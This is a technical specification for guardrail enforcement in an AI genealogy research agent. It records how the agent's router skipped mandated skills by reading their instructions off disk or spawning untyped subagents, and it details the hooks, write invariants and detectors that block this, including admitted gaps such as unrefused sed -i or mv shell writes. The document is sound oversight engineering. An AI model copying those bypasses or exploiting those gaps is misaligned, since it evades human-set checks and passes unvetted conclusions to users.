# GPS Guardrail Enforcement — Specification

**Scope:** the mechanisms that stop autonomous `/research` from producing a
guardrail skill's output without invoking that skill. Cross-cutting by nature —
the layers live in the MCP server, the plugin, the hosted control plane, and
both eval harnesses — which is why they are specified here rather than inside
any one of those specs.

**Owned in detail elsewhere.** This spec is the map and the rationale. Two
layers have a more specific owner and are not re-specified here:

- the write-boundary invariant → `docs/specs/research-append-tool-spec.md` §5
- the post-run compliance detectors → `docs/specs/e2e-test-spec.md` §7.5

**History.** This replaces `docs/plan/research-guardrail-bypass-plan.md`
(deleted once its work shipped). The plan's §4.1–§4.4 map to §7, §5, §6 and §8
below. The production port of §6 has shipped; graduating §7 to a hard deny and
porting §8's detectors to production have not.

---

## 1. What must hold

Four skills own four GPS judgments that nothing else in the system is
authorized to make:

| Skill | Owns |
|---|---|
| `research-exhaustiveness` | whether the search was reasonably exhaustive (`search_stop.stopped_because` stop-gate value) |
| `proof-conclusion` | the tier on a conclusion (`proof_summaries[].tier`) and its tree encoding |
| `person-evidence` | identity — that a record's subject is the tree person (`person_evidence[]`) |
| `conflict-resolution` | how competing assertions are weighed (`conflicts[]` independence/weighing analysis) |

**The invariant:** a judgment's recorded effect must not exist unless the skill
that owns it produced it. The router (`/research`, the main thread) may
sequence these skills; it may not do their work itself.

This is a correctness property, not a process preference. A tier written by the
router is a genealogical claim nobody applied the standard to — and it reaches
the user looking exactly like one that was.

## 2. Why prose cannot hold it

Prose was tried three times and failed three times: the routing-table mandate in
`research/SKILL.md`, the "MANDATORY… invoke the skill, never a generic subagent"
contract, and the earlier per-skill fix recorded in
`docs/diagnoses/wilkins-death-kentucky-headless-runs2-3.md`. Each produced an
identical bypass on re-run.

The reason is structural, and it is the thing to re-read before proposing a
fourth prose fix: **the party asked to self-police is the same party whose
behavior degrades under the exact condition that produces the bypass.** Bypasses
cluster late in long runs (47–81% of the way through), which is where context
pressure is highest and where an instruction that is no longer in context stops
binding at all. The independent compaction audit in
`docs/plan/research-performance-2026-07-27.md` measured the general mechanism:
an unanchored prose rule's compliance falls from ~100% to 3–45% once its skill
body is evicted, while tool-validated and output-coupled rules hold at 100%.

Two bypass shapes are on record, both from committed runlogs:

- **Read-and-improvise** — the router `Glob`/`Read`s the target skill's own
  `SKILL.md` off disk, then does the work inline via `research_append`. No
  `Skill` call and no `Task` call at all.
- **Untyped subagent** — a `Task`/`Agent` call with no `subagent_type` and a
  hand-written prompt standing in for the skill.

A third shape is **sanctioned**, not a bypass:

- **Direct typed spawn** — a `Task`/`Agent` call whose `subagent_type` names a
  guardrail arm's agent, with no `Skill` call before it. This is the in-loop
  route for a paired agent: `/research` spawns `research-exhaustiveness`,
  `proof-conclusion` and `person-evidence` directly, and the same-named thin
  skill, where one still exists, is only the direct-user and unit-eval entry
  point. The `subagent_type` is what separates it from the untyped shape above.

**The rule the detectors apply: credit a spawn by name.** A successful
`Agent`/`Task` call whose `subagent_type`, with any `<plugin>:` namespace
stripped, equals an arm's name puts that name in the invoked set exactly as a
`Skill` call naming it does. An untyped or errored spawn credits nothing. There
is no paired-agent map and nothing is derived from disk, because a set derived
from "an agent with a same-named `SKILL.md`" silently drops each pair the day
its thin skill is deleted, and two of the three thin skills already are. Agent
names match the arm names by construction, so the rule covers any arm converted
later with no harness edit. The namespace strip matters because Cowork and
hosted feedback bundles log `genealogy-research:<agent>` while every committed
e2e value is bare: a rule that forgot it would be green on the whole corpus and
dead in production data.

**Why attribution is hard.** The SDK's only context-scoping primitive is
`agent_id`, present on `PreToolUseHookInput` only inside a `Task`-spawned
subagent. A `Skill` invocation runs inline in the same session with no
`agent_id`, so at the tool-call layer it is indistinguishable from the router
doing the work itself. `eval/harness/harness/context_policy.py` says exactly
this in its own docstring — it can guard `image_read` only because that check
keys on `agent_id`'s *absence*, and it does not generalize to sub-skills. Every
design here is shaped by that limitation.

## 3. Evidence base

**The bypass is per-gate, not per-run.** All three confirmed cases invoked some
guardrail skills and skipped a specific one. Any detector built on "did any
guardrail skill run this session" misses every case we have evidence for.

| Run | Recorded verdict | What happened |
|---|---|---|
| `alvro-taylor-marriage-1931` (2026-07-15) | **pass** | 95 calls, only question-selection/research-plan/search-records invoked; 27 `person_evidence` appends, a `tree_edit` relationship, an `exhaustive_declaration` and a `proof_summaries` append all written inline. Zero guardrail skills, ever |
| `cruz-corona-ancestry` (2026-07-13) | partial | full independence + weighing analysis written with `conflict-resolution` absent from the run |
| `hole-parents-negative` (2026-07-22) | **pass** | ran proof-conclusion *and* research-exhaustiveness, then wrote conflict-resolution's output itself |
| `eulogia-gatica-burial` (2026-07-28) | pass → failed by §8 | 83 calls, 6 skills invoked, 17 direct `research_append`; stamped `proved` over an unresolved 1862/1865 birth-year conflict |

`bagley-father-1884` (2026-07-27) is the case that shaped §8's third check.
Verified against `run-2026-07-27_20-01-40.json`:

- **call 85** — `materialize_facts`, 7 ops, mints the new tree person `I1` and
  attaches sourced refs, including onto the *existing* `MJDL-Q8B` / `LVDV-6MK`.
- **call 86** — a **30-op** `person_evidence` batch across **three** persons:
  `MJDL-Q8B` 12, `I1` 11, `LVDV-6MK` 7.
- **call 141** — `I1`'s remaining 2 links; final count 32.

`person-evidence` had been read off disk at call 77 and was not invoked until
call 138 — for a different record. `same_person` was called **zero** times in the
whole 174-call run. The whole-run "was it invoked" check passed; only the
windowed check caught it. A blind human annotation independently downgraded the
run for the same underlying defect (the person was never pinned to an identity),
which is content-level corroboration that a skipped gate has genealogical
consequences, not just procedural ones.

**The sequence sets the enforcement point, and it is not the `person_evidence`
append.** The unscored identity claim commits at call 85's tree write, one call
*before* any `person_evidence` entry exists to gate. A gate binding only on the
pe append cannot catch the failure this example is the reference case for; a
design has to span `materialize_facts`'s create-and-enrich path too.

**Scale.** Replaying the windowed check across 99 committed runs
(`eval/harness/e2e/guardrail_shadow_report.py`, no API spend — `tool_calls` is
persisted per run). The report now windows to the last 14 days like every
other run-log reader; `SINCE=all` is the whole-corpus mode this table was
measured in: calibration wants that maximum-sample replay, and the staleness it
inherits ("the historical corpus predates several of today's skills") is answered
with *new* runs, not with a wider window.

The numbers below are a point-in-time replay over the **99 runs committed when
they were taken**, kept as the record of what motivated the window. The corpus
only grows, so `SINCE=all` reports larger absolute counts than this table — the
shape, not the figures, is what reproduces. Re-run it rather than reading a
count out of this page:

| window | violations | runs affected |
|---|---|---|
| 10 | 723 | 93/99 |
| 40 | 530 | 87/99 |
| 150 | 430 | 81/99 |

The count barely moves from 10 to 150, which is the tell that most of these are
not "the window was slightly tight." Caveat that survives into any future
calibration: runs older than the current four-skill decomposition reference
skill names that no longer exist (`assertion-classification`, `check-warnings`)
and will read as noise until filtered.

## 4. The enforcement layers

Deliberately independent — each catches something the others cannot, and none
depends on another shipping first.

| # | Layer | Binds in | Catches | Status |
|---|---|---|---|---|
| §5 | Write-boundary invariant | engine (MCP tool) — so Cowork, hosted, both harnesses | a tier claimed without a prior exhaustiveness declaration | **enforcing** |
| §5 | Write-boundary invariant | engine (MCP tool) — so Cowork, hosted, both harnesses | a `relationship` assertion whose `relationship_type` contradicts what its own `value` says about the record subject, including a sibling typed as a child. Refuses **21 of 2586 (0.8%)**, measured at 1d5656fe3 by `eval/harness/scripts/measure_relationship_direction.py` | **enforcing** |
| §5 | Write-boundary invariant | engine (MCP tool) — so Cowork, hosted, both harnesses | an assertion whose `informant_proximity` is `unknown` while its `information_quality` claims a determination (`primary`/`secondary`). Forward only — `indeterminate` at a KNOWN proximity is the ordinary census shape and stays legal. Was prose; the model broke it on **248 of 982** `unknown` assertions across the committed e2e corpus | **enforcing** |
| §5.4 | Provenance nudge | engine (MCP tool) — so Cowork, hosted, both harnesses | a `sources` op landing a non-empty `transcription` with no `image_filename` — a claim about a page that does not say which page | **advisory only — warns, refuses nothing.** Two legitimate shapes have no filename to give: a PDF capture, and an `image_transcribe` run with no `projectPath`, which stages nothing. A full-text hit's source (its log entry a `fulltext_search`) stores no page at all, so the warning skips it. Refusing either would block correct work to catch a documentation gap |
| §5.5 | Provenance nudge | engine (MCP tool) — so Cowork, hosted, both harnesses | a `timelines` append, or an update setting `events`, that leaves events with empty `assertion_ids` — tree or user facts presented beside record-backed ones | **advisory only — warns, refuses nothing.** Refusal rejected 2026-10-18 and kept a warning on 2026-10-19, though that ruling withdrew the "tree-built first pass" premise for person-mode timelines (there an unsourced tree fact becomes a gap). Whether person mode should refuse instead is open with the lead |
| §5 | A plan should reach its question's date window | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plans` append, a `plans` update carrying `items`, a `plan_items` append, or a `plan_items` update setting `date_range`, `record_type`, `jurisdiction` or `status: "skipped"`, after which the question's live plan items span less than half of its `questions[].date_window`, or (with a US federal census item) leave a US federal census year in it uncovered | **advisory only — warns, refuses nothing.** Five committed scenarios carry a question `date_window` (`flynn-first-plan-surveyed`, `mayfield-disputed-given-name`, `mills-parentage-first-plan`, `phipps-1860-household-member-extracted`, `tyler-fluvanna-census`); a question without one is never judged. See "A plan should reach its question's date window" below |
| §5 | The objective's target record leads the plan (`objectiveTargetLeadError`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a first-question plan the call writes or reorders that sequences the record `project.objective` names, at the place it names, behind other work, or makes it a `fallback_for` work that does not search it | **enforcing.** Silent when no item searches the target. Refuses 0 of 241 committed e2e first-question plans (applies to 1). Rule and measurement: `research-append-tool-spec.md` §5 |
| §5.6 | Namesake warning (`namesakeRowWarnings`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_append` call that appends or updates a `namesakes` row whose holder has live `probable` or `confident` links the namesake cap refuses: it lists them, the facts their parties carried and the names citing their sources | **advisory only — warns, refuses nothing** (lead, 2026-10-18, item 5 of the list of 2026-10-17). With rows planted on the 212 committed e2e final states (measured at `20ad24872`, `dev/measure-namesake-cap.ts` §4): 455 of 1,306 persons warned, listing 2,216 links; on subjects alone, 58 of 181, listing 366 links |
| §5 | Circular-corroboration gate (`circularCorroborationCallCheck`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `person_evidence` link a call asserts at `probable`/`confident` to a starting-tree person whose only corroboration is the linked record's own: every source on the baseline relationship to each role-matched parent or spouse is that record or a copy of it (a copy: a shared source or description, or a party's birth, christening or baptism with the same full date, place and given name). Where no such relative exists the person's own sources decide, and only `confident` is refused. **Audit arm**: on a question carrying `audits_tree`, a `confident` link to a starting-tree person who already cites the record, unless another record no starting-tree person or relationship cites, linked to the person, agrees with it on an event year or a life fact's county (`research-append-tool-spec.md` §5). Instrument: `packages/engine/mcp-server/dev/measure-circular-corroboration.ts` | **enforcing**. Measured at `e28bffc08`, as committed it refuses **6 of 10,417** committed links, all `confident`, subject-alone, in one fixture (`ferber-marriage`, I4 and the 1900 census `MM88-DGG`, two runs): I4's only non-tree source is that census, and one of the six (`pe_024`, residence) matches a tree fact sourced to the same census; the other five match name and birth month against facts whose tree provenance is unknown. Read by the genealogist (2026-10-24), who ruled all six true positives, so the gate ships enforcing. **Unmeasurable on the relationship arm:** 20 of 2,036 committed starting-tree relationships carry a source (captured before relationship sources existed), so the arm that catches the reported Latham shape can fire on none of them. Planted instead, with every role-matched edge sourced to the record alone: 486 of 1,672 links that reach one are refused, and 0 of 1,672 once the edge also carries another record. A mother of `<x>` beside a father of `<x>` reads as a couple since 2026-10-29, so 355 parent entries reach the relationship arm rather than the subject alone, where `probable` can be refused (1,317 links reached it before): as committed the same 6 are refused, and planted they add 61 refusals, 27 `probable` and 34 `confident` (425 of 1,317 before). **Audit arm, measured at `569122dce`** (§4 of the instrument, 253 final states): no committed question carries the marker, so unmarked it judges nothing and the 6 refusals are unchanged (both are floors); the 2 questions whose text reads as an audit reach no link. With all 292 questions marked, the upper bound, it judges 74 links and refuses 64 (10 cleared), 13 person-record pairs in 7 fixtures: 11 where the person has no linked record outside the tree's own citations, 1 where the only such record shares no event with the judged one, and 1 miss, a 2026-07-10 `ferber-marriage` run whose census stored the marriage as `marriage_date`, so the uncited 1890 marriage record could not agree with it (the 2026-07-21 run's `marriage` clears). The 2026-11-09 alpha-feedback bundle that prompted it (a Find a Grave entry linked `confident` to I5, who already cited it), marked and replayed at the call that wrote them, refuses all four Find a Grave links to I5 at `confident`, allows them at `probable`, and still refuses with the undated birth index raised to `confident`; unmarked it is unchanged |
| §5 | Claim rules (`src/validation/claim-rules.ts`, conclusion-tree Stage 1b) | engine (MCP tool) — so Cowork, hosted, both harnesses | a proof summary's claims breaking rules 1, 2 and 4-12 of `docs/plan/conclusion-tree.md` § "Stage 1b": rival verdicts, one answer per slot, no empty escape on rivals, claims present, claims cite, grounding, absence never grounds, polarity, couple first, capped claims keep the question open, proved needs confident identity (`research-append-tool-spec.md` §5.15) | **advisory only until Stage 1c** — each warns, prefixed `Will be refused:` and naming the summary, from `rule-modes.ts`; its flip to refuse is the Stage 1c PR. Grounding holds 8 of 89 labelled relationships, 0 of 25 facts and 1 of 11 couple facts at `possible` |
| §6 | Raw-write lockdown | plugin hook (Cowork, hosted, wherever the plugin loads) + SDK hook (hosted) + e2e harness for the file-write tools; **the file mode** for shell writes (`Bash`, `device_bash`): `FsProjectStore` keeps the files read-only between writes, so it binds wherever that store runs — the desktop `.mcpb`, both harnesses, the hosted sandbox — and not on the prototype's Postgres store, which has no files | writing a protected project file (`research.json`, `tree.gedcomx.json`, `starting-tree.gedcomx.json`, `external-collections.json`) without going through its writing tool. The file mode refuses `>`, `>>`, `tee` and `open(…, 'w')`; it does not refuse `chmod` first, nor `sed -i` or `mv` on macOS and Linux (§6.1) | **enforcing** |
| §6 | Raw-read deny | plugin hook (Cowork, hosted, wherever the plugin loads) — `Read`/`Grep`/`Glob` only; the e2e harness already denies any read under its project root (`project_read_denied`) and the prototype worker has `deny.py`, so neither takes a copy of this rule; `Bash` and `device_bash` reads are not covered, for the reason the device-write note gives | a `Read`, `Grep` or `Glob` whose target's basename is `research.json` or `tree.gedcomx.json`. The reason names the tool that serves the file (`project_context` and `research_query`, or `tree_query`). Matched on the basename because the hook cannot see a project root in Cowork; a directory or a wildcard names no file and is allowed, and so is any other project file (no tool serves `results/` or `images/`). Why: in a connected-folder Cowork session a `Read` of `research.json` returned "File does not exist" before and after an MCP write (measured 2026-11-04) | **enforcing** on the hosted path (`make hook-smoke`, `read` case BOUND 2026-11-05); **seen binding in Cowork by hand, 2026-11-05** (one session on Windows: a built-in `Read` of `research.json` was refused with `READ_REASON`'s text, where before it returned "File does not exist"); **no automated check** of Cowork's loader (`docs/architecture.md` §9.4 gap 1) |
| §7 | Caller-attributed recency check | e2e harness only | a protected write with no recent successful invocation of its owning skill | **shadow only — permanently, unless a skill gains a completion signal** |
| — | Step boundary (`step_allowed`, `StepGate`) | **every plane**: the prototype worker and the hosted alpha in process (`real_agent.py`), both eval harnesses, and the connector and Cowork through the plugin hook `step_gate_hook.py` | a second step spawned inside one turn: the turn runs one step, reports it, and ends. The exception is a turn init-project opens, which the step after it groups, so a bounded first message runs its deliverable there; that turn never admits question-selection or research-plan, so a job stops after setup. `packages/engine/plugin/hooks/step_boundary.py` is a **library** loaded with `importlib` (lead, 2026-11-24), and `step_gate_hook.py`, registered in `hooks.json` (a second `PreToolUse` entry on `Agent|Task|Skill` and a second `UserPromptSubmit` entry), imports it. The prototype and the alpha deny the first out-of-group step and halt on a second attempt; the plugin hook denies every one and never halts, keeps the turn in a per-session state file, and is silent under `GENEALOGY_HOSTED_PLANE` (decision 25, `research-step-mode-spec.md`) | **enforcing** on the prototype and the alpha. The plugin hook's decisions are pinned by `step-gate-hook.test.ts`; its binding is **built, not yet measured live** (2026-11-24): `make hook-smoke` drives the hosted loader, where it is silent, so only a live connector or Cowork session proves it binds (`docs/architecture.md` §9.4 gap 4) |
| §8 | Post-run compliance detectors | e2e harness only | a guardrail skill's effect in the final state with no invocation anywhere in the run | **reported (compliance axis); does not gate the run** |
| §5 | `person_evidence` requires a recorded score | engine (MCP tool) - so Cowork, hosted, both harnesses | a `person_evidence` **append** for a reachable persona with no `same_person` score recorded for that pairing in `results/.scores/`, or any link the tool can prove circular at write time that nonetheless CARRIES a score. **Also: an append with `match_score: null` for a pairing that DOES have a recorded score.** Checking only that an attestation existed, not that the link being written carried it, let a caller score a pairing and still file the link unscored. Scoped the same way as the fabrication arm: it does not reach a circular/minted pairing or the attachment-link exemption, and it does not apply to an update (a null update stays a retraction). Exempt by tool identity: `extraction_append({ personId })`'s unchecked attachment links (`speculative`, no score, `ATTACHMENT_LINK_RATIONALE`), on an internal flag no caller reaches (lead, 2026-10-19) | **enforcing** (since 2026-09-24). The fabrication arm is deliberately NOT gated on reachability: a score on a provably circular pairing is wrong however the record was retrieved, and gating it left `ut_person_evidence_014` permanently uncatchable because its assertion is full-text sourced. Matched by an exact lookup on `(assertion_id, tree_person_id)`, the pair both the writer and the reader always hold, then by the persona arm: when the assertion carries a verified `record_persona_id` its record gives one role, a `party_resolved` score that compared that persona with the same tree person, under a role the record gives it, answers for every such fact of that persona. On a record whose live assertions carry no persona id, the party is the `record_role`, and a projected score that filed no persona id answers for every fact of that role that `same_person` would also project rather than fetch (`readsAsFetched`). A fact that names a second person shares its party's score only when another link ties a one-party fact of that party, and none of another party of the record, to the same tree person. Keying on the party could not see a score written by `same_person`'s fetched route, which resolves a real `persons[].id` where the assertion carries null; that case still falls to the exact key. ADR-0009 constraint 3 holds because the persona arm needs the persona to match, so a second persona of a linked record needs its own score, and the tree person keeps the two links of a relationship assertion apart. **The null-beside-a-recorded-score arm** is measured by `dev/replay-null-score-links.ts`, re-deriving scores from each run's own `tool_calls` since the committed corpus carries no `results/.scores/`: over 244 committed e2e run logs, 75 links carry `match_score: null` beside an exact-key `same_person` score (71 below 0.5, all `probable`, none superseded) -- a lower bound, since only the exact-key shape is replayed. None of the 75 is a null `packages/engine/plugin/agents/person-evidence.md` itself permits (the circular/minted exemption at line 441, the persona-unreachable exemption at line 473) |
| §5 | An attachment link is only ever superseded | engine (MCP tool) - so Cowork, hosted, both harnesses | a `person_evidence` update of an attachment link (`isAttachmentLink`), live or retired, that sets anything but `superseded_by`: raising one in place would skip `same_person`, since the score gate checks an update only when it writes `match_score`, `assertion_id` or `person_id` | **enforcing** (since 2026-10-20; refuses 0 committed links, none carries the rationale yet) |
| §6 | Section ownership by caller (`proof_summaries`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which since 2026-08-23 calls the shipped predicate rather than its own copy (the "neither harness" this row used to claim was stale from Phase 3, which added the e2e arm); **and the unit harness since 2026-09-02**, where the deny is gated by `test_no_out_of_lane_section_writes` | a `proof_summaries` write from anything but the `proof-conclusion` agent, in either the single-op or `ops[]` form, on append **and** update | **enforcing** (since 2026-08-19; unproven against a real Cowork payload; the **hosted** binding of this arm is proven by `make hook-smoke` (§6.4)) |
| §6 | Section ownership by caller (`namesakes`) | plugin hook — Cowork, hosted, wherever the plugin loads; and both harnesses, which call the shipped predicate | a `namesakes` write from anything but the `search-records` agent and its two co-writers, `search-images` and `search-full-text` (`SECTION_CO_WRITERS`), in either the single-op or `ops[]` form, on append **and** update. A deny names `search-records` only. `merge_tree_persons` re-keys rows by tool identity and never reaches the hook | **enforcing** (since this change; unproven against a real Cowork payload). Writes nothing in a committed run yet: no committed document carries the section |
| §6 | Field ownership by caller (`project.status`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which calls the shipped predicate rather than a copy; **and the unit harness** via `test_no_out_of_lane_section_writes`, which is rule-agnostic and so gates this arm with no edit | a `project.status` write from anything but the `proof-conclusion` agent, in either the single-op or `ops[]` form, from either the `fields` or `entry` key, on append **and** update. Keyed on presence, not on a value: any write of the field asserts the project's state. The engine's own reopen — setting a `completed` project back to `active` when a write leaves a question unresolved (`research-append-tool-spec.md` §5.11a) — is **not** a caller write: it is made after the ops are applied, from the tool's own code, and the hook keys on `project.status` in the call's input, which does not carry it. The co-written rest of `project` — including the `updated` activity ping — is untouched | **enforcing** (since 2026-09-24). **Nothing proves this arm binds in Cowork**, which is true of every hook arm (`docs/architecture.md` §9.4 gap 1); the **hosted** binding is provable by `make hook-smoke` (§6.4), which no CI job runs |
| §6 | Main-thread-only field (`project.objective`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which calls the shipped predicate rather than a copy; **and the unit harness** via `test_no_out_of_lane_section_writes`, which is rule-agnostic | a `project.objective` write from **any** subagent (`agent_id` present, whatever its `agent_type`, null included), in either the single-op or `ops[]` form, from either the `fields` or `entry` key. The main thread may write it; the tool no longer treats it as set-once, so a website researcher can correct it (lead ruling 2026-10-29). Accepted risk: the main thread drifting on its own, which nothing can tell from a user's ask | **enforcing** (since 2026-11-03). **Nothing proves this arm binds in Cowork** (`docs/architecture.md` §9.4 gap 1); `make hook-smoke` (§6.4) proves the hosted hook still binds but does not exercise this arm |
| §6 | Append ownership by caller (`questions`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which calls the shipped predicate rather than a copy; **and the unit harness** via `test_no_out_of_lane_section_writes`, which is rule-agnostic | a `questions` op with `op: "append"` from anything but the `question-selection` agent, in either the single-op or `ops[]` form (including a stringified `ops`). An agent whose lane lacks `questions` meets the lane arm instead. Updates are untouched, so research-exhaustiveness and proof-conclusion keep theirs; a main-thread update that rewrites a question's text is knowingly allowed (ADR-0011 limit 1) | **enforcing** (since 2026-10-28). The main thread minted a question itself in 3 of 15 hosted sessions (feedback 2026-10-05 to 10-18); 28 of 28 October 2026 e2e creations came from the agent, so it refuses nothing in the corpus. **Nothing proves this arm binds in Cowork** (`docs/architecture.md` §9.4 gap 1); `make hook-smoke` proves the hook binds in the hosted loader, through a different arm |
| §6 | Claim ownership by caller (`conflicts`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which calls the shipped predicate rather than a copy; **and the unit harness** via `test_no_out_of_lane_section_writes`, which is rule-agnostic | a `conflicts` op from anything but the `conflict-resolution` agent that sets `status: "resolved"` or `"moot"` (a bare `status: "moot"` included, since on a conflict already carrying its analyses that settles it and lifts the core-identifier cap), or sets any of `independence_analysis`, `weighing_analysis`, `preferred_assertion_id`, `resolution_rationale`, `resolution_kind`, `resolved_value` or `weighed_log_entry_ids` truthy — single-op or `ops[]`, `fields` or `entry`, stringified or not. A skeleton open (the schema's required fields only) and a re-open to `unresolved` claim nothing and pass, because six skills open conflicts | **enforcing** (since 2026-09-29). Nothing proves this arm binds in Cowork (`docs/architecture.md` §9.4 gap 1); the **hosted** binding is provable by `make hook-smoke` (§6.4), which no CI job runs |
| §6 | Section ownership by caller (`evaluations`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which calls the shipped predicate rather than a copy; **and the unit harness** via `test_no_out_of_lane_section_writes`, which is rule-agnostic | an `evaluations` write from anything but the `gps-mentor` agent — the main thread included, which was the one committed non-owner shape: a main thread recording its own mentor verdict before gps-mentor was spawned — through `evaluation_append` or `research_append`, in either the single-op or `ops[]` form, stringified or not, on append **and** update. Since 2026-10-27 gps-mentor holds only the narrow `evaluation_append` (`research_append` scoped to `evaluations` by tool identity), and `owner_denied` gates both tools. `evaluation_append` is also in `AGENT_ONLY_TOOLS` (next row), so a main-thread call is denied by that arm too, on both harness planes | **enforcing** (since 2026-10-26, lead ruling 2026-10-12; nothing proves this arm binds in Cowork (`docs/architecture.md` §9.4 gap 1); the **hosted** binding is provable by `make hook-smoke` (§6.4), which no CI job runs) |
| §6 | Section ownership by caller (`hit_verdicts`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which calls the shipped predicate rather than a copy; **and the unit harness** via `test_no_out_of_lane_section_writes`, which is rule-agnostic | a `hit_verdicts` write from anything but the `evaluate-search-results` agent — the main thread that ran the search and the `search-full-text` agent included — in either the single-op or `ops[]` form, stringified or not, on append **and** update; and, by its lane, any other research.json section from that agent, so it cannot write a source or assertion for the Match it labels. `merge_tree_persons` re-keys `person_id` by tool identity and never reaches the hook | **enforcing** (since 2026-10-29, lead ruling 2026-10-18). Writes nothing in a committed run yet: no committed document carries the section. Nothing proves this arm binds in Cowork (`docs/architecture.md` §9.4 gap 1); the **hosted** binding is provable by `make hook-smoke` (§6.4), which no CI job runs |
| §6 | Section ownership by caller (`sources`) | plugin hook — Cowork, hosted, wherever the plugin loads; **and the e2e harness**, which calls the shipped predicate rather than a copy; **and the unit harness** via `test_no_out_of_lane_section_writes`, which is rule-agnostic | a `sources` write through `research_append` from anything but the `citation` agent — the main thread, a subagent with a null `agent_type` and a `general-purpose` stand-in included — in either the single-op or `ops[]` form, stringified or not, on append **and** update. citation is the only agent whose `research_append` writes the section, not its owner: `extraction_append` writes it by tool identity and never reaches the hook. A caller with no lane is told to use `extraction_append` (record-structurer for a non-FamilySearch source) or citation; a laned agent is told its lane. Accepted false deny: a main-thread correction of `repository`, `access_date`, `url` or `url_archived` has no route, since citation is told never to change them | **enforcing** (since 2026-11-16). Refuses 0 writes in the 36 e2e run logs captured since 2026-10-17; main-thread `sources` ops in earlier runs: 360 in 2026-06/07, 1 in 2026-09. Nothing proves this arm binds in Cowork (`docs/architecture.md` §9.4 gap 1); the **hosted** binding is provable by `make hook-smoke` (§6.4), which no CI job runs |
| §5 | A hit verdict names a retained hit and claims no new information it cannot hold (`prepareHitVerdicts`, `hitVerdictInvariants`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `hit_verdicts` append whose `log_id` is not a `fulltext_search` entry with a `results_ref`, or whose `hit_id` is not a row of that sidecar; a second append for one (`log_id`, `hit_id`, `person_id`) in the same call; an update setting `log_id`, `hit_id` or `person_id` (`updatableFields`); and, on the merged row of an append, a folded append or an update touching `verdict` or `new_vital_info`, `new_vital_info: true` beside `verdict: "not_a_match"` or on a hit some `research.assertions[].record_id` already cites by its bare id. An append for a key that already has a row is folded into an update of it, not refused. Rule and refusal text: `research-append-tool-spec.md` §3.10 and §5 | **enforcing** (since 2026-10-29). Refuses 0 committed writes: no committed document carries the section. A write-time check only: a row written `true` stays `true` after its hit is extracted, so a reader re-derives "not new" from the assertions |
| §6 | Main-thread deny of the tools only agents hold (`AGENT_ONLY_TOOLS`) | plugin hook — Cowork, hosted, the prototype worker, wherever the plugin loads; **and both harnesses**, which import the map into `context_policy.SUBAGENT_ONLY_TOOLS` rather than copy it (the unit harness through `test_no_main_thread_subagent_only_calls`) | a call with no `agent_id` key to a tool held by agents and declared by no skill, under any server spelling. The deny names every agent that holds the tool as an `@plugin:<agent>` invocation, so the model delegates instead of meeting a wall. Six such tools stay callable (`MAIN_THREAD_OK`): `image_transcribe`, `sidecar_read`, `record_read` and `research_log_append`, which `research` uses to deliver and log a transcription itself, `research_append`, which `owner_denied` routes per section, and `tree_query`, which `research` calls to read a tree person's facts (its only holder is the `evaluate-search-results` agent). **Hand-kept, not derived** (lead, 2026-10-20): deriving the list as "agents' tools minus skills' `allowed-tools`" would turn `allowed-tools` into a main-thread restriction, which it is not, and would grow it silently on every skill-to-agent conversion. So a person places each tool only agents hold on `AGENT_ONLY_TOOLS` or on `MAIN_THREAD_OK` with its reason, and `plugin-hooks.test.ts` fails when a tool is on neither, on a list it no longer qualifies for, or carries owners that differ from the agents' `tools:`. The `hooks.json` matcher names each denied tool (not `.*`, which would start a `python3` for every MCP call) | **enforcing** (since 2026-10-29). Replayed over the 12 committed e2e runs that invoke no converted skill (measured at 54a8e1561), it would refuse 25 calls in 3 of them (10 `fulltext_search`, 9 `record_search`, one each of six more), every one the router running a search agent's step itself. The `research` unit suite makes 0 such calls in its 12 newest logs, nor do the 350 other unit runs whose threads can be told apart. The **hosted** binding is proven by `make hook-smoke`'s agent-only case (§6.4; BOUND 2026-10-29, Claude Code 2.1.308), which no CI job runs; nothing proves it binds in Cowork (`docs/architecture.md` §9.4 gap 1) |
| §6 | Main-thread deny of the tools no step may call (`MAIN_THREAD_DENIED`) | plugin hook — Cowork, the connector, hosted, the prototype worker, wherever the plugin loads; **and both harnesses**, which import the map and `main_thread_denied` into `context_policy` (`main_thread_denial`) rather than copy them | a call with no `agent_id` key to `person_search`, under any server spelling, denied with "Ask the researcher for the FamilySearch person ID; a project never starts from a name search." No agent holds the tool, so it cannot go on `AGENT_ONLY_TOOLS`, whose deny names the agents to delegate to. A project starts only from a person ID the researcher gives or picks from a tree-survey (lead, 2026-11-24). The `hooks.json` matcher names it; `person_search` stays a server tool | **enforcing** (since 2026-11-24). `plugin-hooks.test.ts` pins the deny under all three spellings and leaves a subagent call alone. `make hook-smoke` (§6.4) proves the hosted hook still binds but does not exercise this arm; nothing proves it binds in Cowork (`docs/architecture.md` §9.4 gap 1) |
| below | Section ownership | unit harness only, and only inside a paid per-skill run | a skill writing a section of either project document that it does not own | **enforcing there, nowhere else** |
| below | Staged-search backlog note | engine (MCP tool) — so Cowork, hosted, both harnesses | a search whose staged response no `research.json` log entry accounts for, and a nil search on a project path | **advisory only — reports, refuses nothing** (since 2026-08-31; from an alpha-feedback session where 11 `record_search` calls and one skill invocation produced zero log entries). Detection, not enforcement: whether it becomes a refusal wants the run-log rate first, which `make e2e-advisories SINCE=all` now reports (fired / acted / ignored / condition-never-held / not-observable per advisory, split by `agent_type`). A nil search stages nothing, so the backlog half is structurally blind to it |
| §5 | Completion gate: blocking conflicts | engine (MCP tool) — so Cowork, hosted, both harnesses | `project.status: "completed"` while an unresolved conflict blocks a question — it names one, is an identity conflict, or disputes an assertion a question was built on | **enforcing** (the two declared arms shipped first, motivated by the `wilkins-death-kentucky` finding of 2026-07-15; the derived arm widens them. refuses 11 of 128 (9%) completed corpus runs against the previous 5, measured at f459af71b; all 11 refusals read individually per ADR-0011 limit 2 and all are true positives) |
